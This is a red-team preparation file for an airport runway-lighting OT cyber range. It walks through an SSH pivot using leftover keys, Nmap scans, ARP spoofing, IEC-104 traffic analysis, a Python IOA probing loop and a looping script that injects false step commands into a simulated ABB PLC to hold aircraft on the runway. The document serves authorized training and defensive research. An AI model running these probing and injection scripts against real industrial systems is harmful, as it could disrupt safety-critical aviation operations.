# Aviation Runway Simulation System Exploit and Attack Path Introduction

This document is the preparation file describes a possible red-team attack-path scenario against the Aviation Runway Light Simulation OT environment (Cyber Range) for authorized testing, training, and defensive research only. We will give the step by step ideas about how to exploit the system then implement the False Command Injection Attack focus on the ABB AC500 PLC simulator's changeable memory IOA points.  

> Note : This document only include the attack path and scenario on the OT part. Do **not** use these procedures on production systems without explicit written permission from system owners and appropriate legal approvals.

[TOC]

------

### Introduction

This preparation file summarizes a staged attack path against an airport OT network with the objective of injecting false IEC-104 control commands to a runway lighting PLC (false command injection — FCI). The focus is the OT portion of the attack; supporting IT-side steps appear where relevant. The scenario centers on ABB AC500 PLCs whose changeable memory IOA points are abused to force unsafe actuator states. The network configuration and attack path is show in below diagram:

![](1_CaseStudy_FCI_Img/s_02.png)

The attacker follows six main steps to move from an IT network into the OT environment, discover IEC-104 devices, identify writable control points, and inject false commands to a runway light controller:

- Compromise a misconfigured Tower OCC workstation
- Network discovery (Nmap) of the Tower/OCC subnet
- ARP spoofing to mirror/eavesdrop HMI ↔ PLC traffic
- Analyze IEC-104 traffic to detect PLCs and memory mapping
- Probe to find changeable IOA (CP) points on the target PLC
- Deliver a persistent false command injection to the PLC



------

### Step 1 — Compromise the misconfigured Tower OCC workstation

In the attack scenario configuration, a temporary workstation was left accessible via an SSH routing rule that should have been removed after testing. The routing rule permits remote login from an IT-side host into the workstation on the Level-2 OT network. A red-team operator can leverage this misconfiguration to jump from the IT network into OT.

From the IT-side host, the attacker locates the test engineer’s artifacts (e.g., shell history or private keys) to reach the workstation. Example artifacts observed on the adversary host:

```
cat ~/.bash_histor
```

 SSH usage captured in logs:

```
ssh -i /user/testEnginer/testKey.pem testEnginer@10.107.121.5
```

**Finding:** misconfigured routing + leftover credentials provide initial OT foothold.



------

### Step 2 — Network discovery (Nmap)

From the compromised workstation the attacker performs subnet discovery to enumerate OT hosts. Example scan:

```
nmap 10.107.121.0/24 
```

**Finding**: two IP address `10.107.121.1` and `10.107.121.7`

Then he use the nmap to scan the port and possible OS version of the 2 target IP addresses to identify HMI hosts (Windows) and network switches with commands:

```
nmap -sV 10.107.121.7
nmap -sV 10.107.121.1
```

**Result:** two candidate IPs identified `10.107.121.1` and `10.107.121.7`; HMI is identified and selected for traffic analysis.



------

### Step 3 — ARP spoofing and traffic capture

With the HMI and switch IPs identified, the attacker uses an ARP-poisoning tool (e.g., Ettercap) to redirect traffic through the compromised workstation and capture packets for off-line analysis.

**Original traffic flow**

```mermaid
flowchart LR
    A[Tower_OCC_HMI] --> |IEC60870-5-104|B
    B[Switch_OP] --> |IEC60870-5-104|A

```

**Traffic flow during ARP-poisoning**

```mermaid
flowchart LR
    A[Tower_OCC_HMI] --> |IEC60870-5-104|B
    B[Victim_Workstation] --> |IEC60870-5-104|D
    B[Victim_Workstation] -->|pcap|C
    C[Traffic_Mirroing]
    D[Switch_OP] --> |IEC60870-5-104|A
```

**Key findings from mirrored traffic:**

- The OT protocol in use is **IEC 60870-5-104 (IEC-104)**.
- Multiple remote PLC nodes report to the HMI (5 nodes observed from a different subnet).



------

### Step 4 — IEC-104 packet analysis & PLC detection

The packet analysis reveals reporting patterns and station addresses consistent with multiple PLCs. The attacker builds a memory mapping inventory for the five PLCs discovered.

**Example PLC metadata (summary):**

- **PLC01** — `air-ed-plc01-air` — IP `10.107.108.5` — Station index `11`
- **PLC02** — `air-ed-plc02-air` — IP `10.107.108.6` — Station index `12`
- **PLC03** — `air-ed-plc03-air` — IP `10.107.108.7` — Station index `13`
- **PLC04** — `air-ed-plc04-air` — IP `10.107.108.8` — Station index `14`
- **PLC05** — `air-ed-plc05-air` — IP `10.107.108.9` — Station index `15`

The attacker build 5 memory mapping  tables as shown below:

#### PLC01 : air-ed-plc01-air

- **PLC IP Address**: 10.107.108.5
- **PLC type** : IEC104-PLC
- **PLC Station Index**: 11

**Airport CI State Sensor Memory Config**

Power OFF : `False` , Power ON : `True`, Measurement Point Type: `MP`

| Memory Point IOA | Point Type | Memory Point Val Type |
| ---------------- | ---------- | --------------------- |
| `0x000001`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000002`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000003`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000004`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000005`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000006`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000007`       | MP         | `c104.Type.M_SP_NA_1` |
|                  |            |                       |

#### PLC02: air-ed-plc02-air

- **PLC IP Address**: 10.107.108.6
- **PLC type** : IEC104-PLC
- **PLC Station Index**: 12

**Airport Runway Light Power Sensor Memory Config**

Power OFF : `False` , Power ON : `True`, Measurement Point Type: `MP`

| Memory Point IOA | Point Type | Memory Point Type     |
| ---------------- | ---------- | --------------------- |
| `0x000001`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000002`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000003`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000004`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000005`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000006`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000007`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000008`       | MP         | `c104.Type.M_SP_NA_1` |

#### PLC03 : air-ed-plc03-air

- **PLC IP Address**: 10.107.108.7
- **PLC type** : IEC104-PLC
- **PLC Station Index**: 13

**Airport Runway Light Power Sensor Memory Config**

Power OFF : `False` , Power ON : `True`, Measurement Point Type: `MP`

| Memory Point IOA | Point Type | Memory Point Type     |
| ---------------- | ---------- | --------------------- |
| `0x000001`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000002`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000003`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000004`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000005`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000006`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000007`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000008`       | MP         | `c104.Type.M_SP_NA_1` |

#### PLC04 : air-ed-plc04-air

- **PLC IP Address**: 10.107.108.8
- **PLC type** : IEC104-PLC
- **PLC Station Index**: 14

**Airport Runway Light State Sensor Memory Config**

Power OFF : `False` , Power ON : `True`, Measurement Point Type: `MP`

| Memory Point IOA | Point Type | Memory Point Type     |
| ---------------- | ---------- | --------------------- |
| `0x000001`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000002`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000003`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000004`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000005`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000006`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000007`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000008`       | MP         | `c104.Type.M_SP_NA_1` |

#### PCL05 : air-ed-plc05-air

- **PLC IP Address**: 10.107.108.9
- **PLC type** : IEC104-PLC
- **PLC Station Index**: 15

**Airport Runway Light State Sensor Memory Config**

Power OFF : `False` , Power ON : `True`, Measurement Point Type: `MP`

| Memory Point IOA | Point Type | Memory Point Type     |
| ---------------- | ---------- | --------------------- |
| `0x000001`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000002`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000003`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000004`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000005`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000006`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000007`       | MP         | `c104.Type.M_SP_NA_1` |
| `0x000008`       | MP         | `c104.Type.M_SP_NA_1` |



------

### Step 5 — Identify changeable IOA memory points (CP)

Traffic monitoring shows that PLC01 and PLC02 have frequently changing values and are likely controlling the for the runway currently in use. The attacker needs to identify which IEC-104 IOA points are *changeable* (such as controllable via CP/C_RC types) rather than read-only measurement points.

The attacker installed the python c104 lib:  https://iec104-python.readthedocs.io/latest/ to build the memory points probing program then try every memory from 9 to 16777215 with every kind of IEC104 port type list in this link: https://infosys.beckhoff.com/english.php?content=../content/1033/tf6500_tc3_iec60870_5_10x/984447883.html&id=. Or use the IEC 104 communication lib in this link: https://github.com/LiuYuancheng/PLC_and_RTU_Simulator/blob/main/IEC_104_PLC_Simulator/src/iec104Comm.py

This is sample scan code: 

```python
STATION_ADDR = 11
client = iec104Comm.iec104Client('10.107.108.6', port=2404)
client.addStation(STATION_ADDR)
for ioa in range(9, 3000):
	client.addPoint(STATION_ADDR, ioa, pointType=C_STEP_TYPE)
client.startConnection()
ioa_list = []
for ioa in range(9, 3000)
	result = client.getServerPointValue(STATION_ADDR, ioa)
	if result != None:
		ioa_list.append(ioa)
```

The attacker uses an IEC-104 client library to probe IOA addresses and record any server responses that indicate writable control points. Then he record the not "None" read response IOA point address to build a attack points table as shown below:

**Airport Runway Light Power Controller Memory Config**

Auto Mode: `c104.Step.INVALID_0` , Manual  Power OFF :  `c104.Step.LOWER` , Manual  Power ON : `c104.Step.HIGHER`, Changeable Point Type: `CP`

| Memory Point IOA | Point Type | Memory Point Type     | Init Val              |
| ---------------- | ---------- | --------------------- | --------------------- |
| `0x000011`       | CP         | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000012`       | CP         | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000013`       | CP         | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000014`       | CP         | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000015`       | CP         | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000016`       | CP         | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000017`       | CP         | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |
| `0x000018`       | CP         | `c104.Type.C_RC_TA_1` | `c104.Step.INVALID_0` |



------

### Step 6 — Implement false command injection attack

Once the changeable IOA points are identified, the attacker can script repeated writes to that address to force control changes. Below is an example to inject false light power turn on command to the PLC:

```
#-----------------------------------------------------------------------------
#-----------------------------------------------------------------------------
# same station and point configuration as the server side.
STATION_ADDR = 11
OVERRD_MEMORY_IOA = 13

client = iec104Comm.iec104Client('127.0.0.1', port=2404)

client.addStation(STATION_ADDR)
client.addPoint(STATION_ADDR, OVERRD_MEMORY_IOA, pointType=C_STEP_TYPE)
client.startConnection()
print("Start the runway take off light signal FCI attack...")
time.sleep(4)

while True:
    print("False command value IEC104 Step HIGHER to PLC %s data block address %s" %(STATION_ADDR, OVERRD_MEMORY_IOA))
    client.setServerPointStepValue(STATION_ADDR, OVERRD_MEMORY_IOA, c104.Step.HIGHER)
    time.sleep(1)

client.stopConnection()
```

When he executed the program, the attack scrip will keep overwrite the PLC's control setting via inject the false value `c104.Step.HIGHER` to the take off holding control PLC to block the plane take off process.



------

### Step 7 —  Cascading operational impact

After successful false command injection against the runway light PLC can produce operational cascades:

- An inbound aircraft (**Plane-02**) reaches final approach pattern while the departure aircraft (**Plane-01**) remains at the departure hold point because the physical take-off light was never turned off. The plane02 pilot detect the runway occupied scenario from the radar and vision.
- The inbound pilot executes an emergency missed approach / go-around  (aborts landing and climbs back to the published holding pattern) to avoid possible collision.
- Plane-02 re-enters the holding pattern and may be vectored or sequenced behind other traffic; fuel burn increases as the flight remains airborne longer than planned.

After extended loitering, the inbound pilot declares a **fuel-low** condition to ATC. This immediately upgrades the flight’s priority and triggers emergency handling/landing sequencing. The simulator displays the fuel-low alarm and the resulting operational escalation. (As shown in the physical world simulator below) 

![](1_CaseStudy_FCI_Img/s_20.png)



------

> last edit by 11/10/2025 